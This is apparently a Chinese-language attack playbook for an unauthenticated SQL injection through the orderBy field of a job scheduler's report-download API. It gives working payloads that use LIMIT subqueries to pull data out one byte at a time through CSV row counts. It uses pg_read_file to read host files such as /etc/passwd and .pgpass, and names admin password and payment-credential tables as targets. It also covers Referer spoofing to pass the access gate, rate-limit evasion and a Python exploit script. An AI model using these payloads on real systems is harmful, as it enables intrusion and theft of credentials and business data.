# 报表任务 orderBy 原样拼接 ORDER BY → 零鉴权 SQL 注入（LIMIT 数值外带 + pg_read_file 文件读）

> 目标形态：`jobs.<主域>` / `dev-jobs.<主域>` 内部 cron 调度器 + Bull/Redis 队列 + PostgreSQL 报表查询 → S3 CSV → 邮件
> 入口：`POST /api/v1/job/add-download-reports-job`（**无任何鉴权**）
> 注入点：`body.filters.orderBy`
> 已验证：jobs.<主域>（finding#400）、dev-jobs.<主域>（finding#413 / #414），2026-11-07

## 0. 一句话原理

`filters.orderBy` 被**原样拼进**报表 SQL 的 `ORDER BY` 子句（未参数化、未做列名白名单/标识符转义），
服务端在其后追加 ` <orderDirection>`。因此：

```
ORDER BY <orderBy> <orderDirection>
```

只要在 orderBy 里用 `--` 注释掉尾部，就能让注入表达式成为**整条语句的末尾子句**，
从而续接 `LIMIT (select ...)` —— 报表 CSV 的数据行数直接等于表达式求值结果。
在 PostgreSQL 角色为 superuser 时，表达式里可调 `pg_read_file` / `pg_ls_dir` 读 DB 主机文件。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 直连目标 443，`--noproxy '*'`（走代理可能落到不同 ALB 边缘） |
| ALB 门禁 | 请求头 `Referer` 含 `jobs.<主域>` 子串（只做子串校验，可伪造）。不带 → `403` + `server: awselb/2.0` + 118B `<h1>403 Forbidden</h1>`；`dev-jobs.<主域>` 天然包含该子串 |
| 鉴权 | 不需要。无 Cookie / 无 Authorization / 无 Basic |
| 收信 | 一个自控邮箱（mail.tm 之类临时邮箱足够）；`adminEmail` 完全由请求方控制 |
| adminId | 1/2/3/4 为有效管理员桶；不存在 → `400 AdminNotFound (code 3044)`。该参数按整型处理，不是注入点 |
| 限流 | 同一 adminId **原始字符串**桶约 1–3 分钟 1 次，快了 → `429`；`"01"` / `"  001"` / `"   1"` 可开新桶 |
| 数据区间 | 必须命中真实数据；空区间时 ORDER BY 表达式不求值，注入静默无效果 |

## 2. 基线请求

```http
POST /api/v1/job/add-download-reports-job HTTP/1.1
Host: dev-jobs.<主域>
Referer: https://dev-jobs.<主域>/
Content-Type: application/json

{"adminId":"1",
 "adminEmail":"<自控邮箱>",
 "reportName":"getBankingTransaction",
 "reportFields":{"R":"user_id"},
 "filters":{"startDate":"2000-01-01T00:00:00+08:00",
            "endDate":"2026-11-07T23:59:59+08:00",
            "orderBy":"user_id",
            "orderDirection":"asc"}}
```

→ `200 {"data":{"success":true,"message":"Your report is being generated...","jobId":...}}`
→ 约 10s 后邮箱收到 `PrizeRiot Report` 类邮件，正文含
`https://<bucket>.s3.<region>.amazonaws.com/reports/<epoch>_getbankingtransaction.csv?X-Amz-...&X-Amz-Expires=604800`
→ 匿名 GET 该预签名链接得 CSV。**CSV 数据行数（去掉表头）就是后续信道。**

## 3. 三个正控（证明 raw 拼接）

1. `orderBy="user_id, amount"`, `orderDirection=desc` → 逗号进入 SQL 语法，`ORDER BY user_id ASC, amount DESC`，排序反转
2. `orderBy="1"`, `desc` → 按 SELECT 列表第 1 列排序（位置排序语法成立）
3. `orderBy="random()"`, `desc` → 行序完全随机（标量函数被求值）

三者成立 ⇒ orderBy 是**表达式注入**，不是列名白名单。

## 4. 核心信道：续接 LIMIT 把 CSV 行数变成数值外带 ★

### 4.1 为什么能续接

若实现是 `... ORDER BY ${orderBy} ${orderDirection}`，则：

```
orderBy = "user_id limit (select 3) --"
实际 SQL = ... ORDER BY user_id limit (select 3) -- asc
```

`--` 注释掉尾部 `asc`，`LIMIT` 作为合法子句接上，查询行数 = 表达式值。

### 4.2 实测判据（dev-jobs，finding#414）

| orderBy | CSV 数据行 | 结论 |
|---|---|---|
| `user_id`（基线） | 3197 | 全量 |
| `user_id limit 0 --` | 0 | 行数可控 |
| `user_id limit (select 3) --` | 3 | 表达式求值且直接决定行数 |
| `user_id limit (select length(pg_read_file('/etc/passwd'))) --` | 1034 | = `/etc/passwd` 字节数 ⇒ 文件被真实读取 |
| `user_id limit (select case when (select rolsuper from pg_roles where rolname=current_user) then 1 else 0 end) --` | 1 | 当前角色 rolsuper=true |
| `user_id limit (select ascii(substr(current_user::text,1,1))) --` | 112 (`p`) | 单请求取一个 ASCII 字节 |
| `user_id limit (select length(pg_read_file('/nonexistent_zzzz'))) --` | 无邮件无 CSV | 负控：求值失败 job 失败 ⇒ 行数确由表达式决定 |

### 4.3 读取任意字符串

```
orderBy = "user_id limit (select ascii(substr(<标量子查询>,<i>,1))) --"
```

- 行数 = ASCII 值。可表示 0–126（若 LIMIT 0 视为无行会导致 0/null 混淆，可用 `ascii(...)+1` 绕）。
- >126 的字节：取 `floor(ascii(...)/2)` 与奇偶两次，或 `ascii(...)-100`；也可用 `length`/`bit_length` 组合。
- 标量子查询示例（读库）：
  - `select settings::text from payment_providers limit 1`
  - `select key from global_settings order by key limit 1`
  - `select coalesce(password,'') from admin_users limit 1`
- 从 finding#414 起，用该信道已读出 dev 库 payment_providers / global_settings / admin_users 的元数据与字段内容。

### 4.4 为什么这比排序盲注强

原先的 1 bit 判据（`CASE WHEN <cond> THEN user_id ELSE -user_id END` 看首行是否反转）每 bit 一次请求；
LIMIT 续接后**一个请求出一整字节**，且不需要分析行序，只需数行数，脚本极简。

## 5. 文件系统读取（限定 DB 主机、postgres OS 用户可读）

判特权先：

```
orderBy="user_id limit (select case when (select rolsuper from pg_roles where rolname=current_user) then 1 else 0 end) --"
→ 1 行 = superuser（本次 dev 库实测成立）
```

然后：

```
# 文件长度
orderBy="user_id limit (select length(pg_read_file('/path'))) --"
# 逐段取内容（真实换行/不可打印字符会破坏 ascii 单字节方案，用 substr + 转 hex 更稳）
orderBy="user_id limit (select ('x'||substr(encode(pg_read_file('/path'),'hex'),1,2))::bit(8)::int) --"
# 目录列举
orderBy="user_id limit (select count(*) from pg_ls_dir('/var/lib/postgresql')) --"
```

边界：`pg_read_file` 只能读 **DB 服务端主机**上 postgres 进程可读的文件，且需 superuser 或
`pg_read_server_files` 成员；`pg_read_file` 有 offset/length 参数，超大文件分段读。
高价值目标：`.env`、应用 config、S3/支付通道凭据、`/var/lib/postgresql/.pgpass`、AWS 实例元数据不可达（无网络原语）。
**不能**借此执行命令；`COPY ... PROGRAM` / 堆叠语句在 prepared statement 下会被拒
（`cannot insert multiple commands into a prepared statement`）。

与 RDS/Aurora 的对照：托管库角色通常 rolsuper=false、仅 rds_superuser，`pg_read_file` 被拒
（见知识库 negative 条目 `aurora-rds-上-postgresql-order-by-注入的升级上限-...`）。
本目标能读文件，说明是自建/非 RDS 或高权限角色，属少见且高价值组合。

## 6. 边界

- 只读原语：ORDER BY 标量表达式 + LIMIT；不要指望写库/RCE。
- 输出带宽受限于“每次请求要收一封信 + 数行数”，配合 adminId 变体绕限流可并发（实测 18 个并发全部 200，无全局 IP 限流）。
- 偶发投递丢失：同批请求有 200 但未出 CSV 的情况，**关键取值必须重试/双次核对**。
- 该接口本身就是零鉴权数据外带面（`reportFields` 指定列、`filters` 指定时间窗），不注入也能拉业务数据。

## 7. 快速复现脚本骨架（Python）

```python
import json, time, requests, urllib3
urllib3.disable_warnings()
S = requests.Session(); S.trust_env = False; S.verify = False
BASE = "https://dev-jobs.<主域>"
REF  = "https://dev-jobs.<主域>/"
BODY = {"adminId": "1", "adminEmail": "<自控邮箱>",
        "reportName": "getBankingTransaction",
        "reportFields": {"R": "user_id"},
        "filters": {"startDate": "2000-01-01T00:00:00+08:00",
                    "endDate": "2026-11-07T23:59:59+08:00"}}

def submit(order_by, admin_id="1"):
    b = json.loads(json.dumps(BODY))
    b["adminId"] = admin_id
    b["filters"]["orderBy"] = order_by
    b["filters"]["orderDirection"] = "asc"
    r = S.post(f"{BASE}/api/v1/job/add-download-reports-job", json=b,
               headers={"Referer": REF, "Content-Type": "application/json"}, timeout=40)
    return r.status_code, r.text

def value(expr, admin_id="1"):
    """返回 CSV 数据行数（= expr 的整数值）"""
    code, txt = submit(f"user_id limit ({expr}) --", admin_id)
    assert code == 200, (code, txt)
    url = wait_mail_and_get_csv_url()      # 轮询自控邮箱，取 click -> 302 Location
    rows = download_csv(url).count("\n") - 2   # 去表头 + 末尾空行
    return rows

# 实测序列
assert value("select 3") == 3
assert value("select length(pg_read_file('/etc/passwd'))") == 1034
assert value("select case when (select rolsuper from pg_roles where rolname=current_user) then 1 else 0 end") == 1
```

限流：同 adminId 桶 1–3 分钟 1 次；轮换 `"1"` / `"01"` / `" 1"` / `"  001"`（均解析为管理员 1）开新桶并绕过；
无效管理员变体（解析为 3/4）返回 `400 AdminNotFound(3044)`。

## 8. dev-jobs 变体补充

- 与 jobs 同 sink、同 body、同 ALB 门禁；`Referer: https://dev-jobs.<主域>/` 即可（含 `jobs.<主域>` 子串）。
- `orderBy="row_number() over ()"` → 正常出 CSV；`orderBy="row_number() over (order by created_at)"` → 200 success 但无邮件无 CSV，
  是“表达式被真实求值”的省事判据（但取不到数，取数走第 4 节）。
- `adminId="0+1"` → `500 InternalServerError`，后端 Postgres `invalid input syntax for type integer: "0+1"` ⇒ adminId 整型化，非注入点。

## 9. 失败原因对照

| 现象 | 原因 |
|---|---|
| 403 + 118B `<h1>403 Forbidden</h1>` + `server: awselb/2.0` | 没带 `Referer`（或子串不含） |
| 403 + 大段 HTML | 不是这个 ALB（可能是 CF/WAF），口径不同 |
| 200 success 但一直无邮件 | 日期区间无数据（表达式不求值）/ adminEmail 错 / 同桶 429 / 任务偶发丢失（重试） |
| 200 + 邮件但 CSV 只有表头 | 注入表达式返回 0 或 NULL |
| job 失败无 CSV | 表达式报错（如读不存在文件、类型错误）——本身可作布尔判据 |
